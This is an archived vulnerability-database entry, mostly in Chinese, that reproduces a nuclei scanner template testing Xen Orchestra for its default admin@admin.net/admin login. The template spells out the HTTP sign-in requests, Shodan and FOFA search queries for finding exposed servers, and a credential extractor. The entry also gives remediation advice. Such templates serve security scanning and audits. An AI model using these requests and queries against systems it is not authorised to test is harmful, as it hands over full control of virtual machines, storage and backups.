---
title: 'xen-orchestra-default-login: Xen Orchestra - Default Login'
cve: ''
severity: 高危
type: ''
vendor: vates
product: xen_orchestra
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xen-orchestra/xen-orchestra-default-login.yaml
biupoc_url: https://poc.biu.life/ti/vfNkMmLHVHwGUpmhgFsBpKkOaa31ry7xD3erKYsf2v0oz_ljuR-mky1w-NUVDgbwkR7N6EIklBOO7KBXjPGqMINVkgca
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xen-orchestra/xen-orchestra-default-login.yaml
---

# xen-orchestra-default-login: Xen Orchestra - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vfNkMmLHVHwGUpmhgFsBpKkOaa31ry7xD3erKYsf2v0oz_ljuR-mky1w-NUVDgbwkR7N6EIklBOO7KBXjPGqMINVkgca) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：xen_orchestra
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Xen Orchestra was found using default credentials. On first start, when no user exists, xo-server creates an administrator account admin@admin.net with the password "admin". An attacker who logs in gains full administrative control over the managed XCP-ng/XenServer pools, including all virtual machines, storage and backups.

## PoC

```yaml
id: xen-orchestra-default-login

info:
  name: Xen Orchestra - Default Login
  author: s4e-io
  severity: high
  description: |
    Xen Orchestra was found using default credentials. On first start, when no user exists, xo-server creates an administrator account admin@admin.net with the password "admin". An attacker who logs in gains full administrative control over the managed XCP-ng/XenServer pools, including all virtual machines, storage and backups.
  impact: |
    An attacker with default credentials gains administrator access to Xen Orchestra, allowing them to start, stop, delete or export virtual machines, access VM consoles and tamper with backups across all connected hypervisors.
  remediation: |
    Create a new administrator account with a strong password and remove the default admin@admin.net account.
  reference:
    - https://docs.xen-orchestra.com/installation
    - https://docs.xen-orchestra.com/troubleshooting
    - https://github.com/vatesfr/xen-orchestra/blob/master/packages/xo-server/src/xo-mixins/subjects.mjs
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    vendor: vates
    product: xen_orchestra
    shodan-query: http.title:"Xen Orchestra"
    fofa-query: title="Xen Orchestra"
  tags: xen-orchestra,vates,xcp-ng,default-login,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /signin HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "<title>Xen Orchestra</title>","signin/local")'
        condition: and
        internal: true

  - raw:
      - |
        POST /signin/local HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{url_encode(username)}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin@admin.net
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 303'
          - 'regex("(?mi)^set-cookie:\\s*token=", header)'
          - '!regex("(?mi)^location:\\s*/signin", header)'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4a0a00473045022034734930160e0c11bb04b2ad9a6cd586506ff08bccf5449da12b09fbdfdb676d022100e1b4f10b42cf201cb8dfb21a48ca09bbaa0abd839cc7564011da8ad2ed20d668:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_xen-orchestra-default-login-xen-orchestra-default-login.yaml`](../../pocs/2026/2026_xen-orchestra-default-login-xen-orchestra-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xen-orchestra/xen-orchestra-default-login.yaml
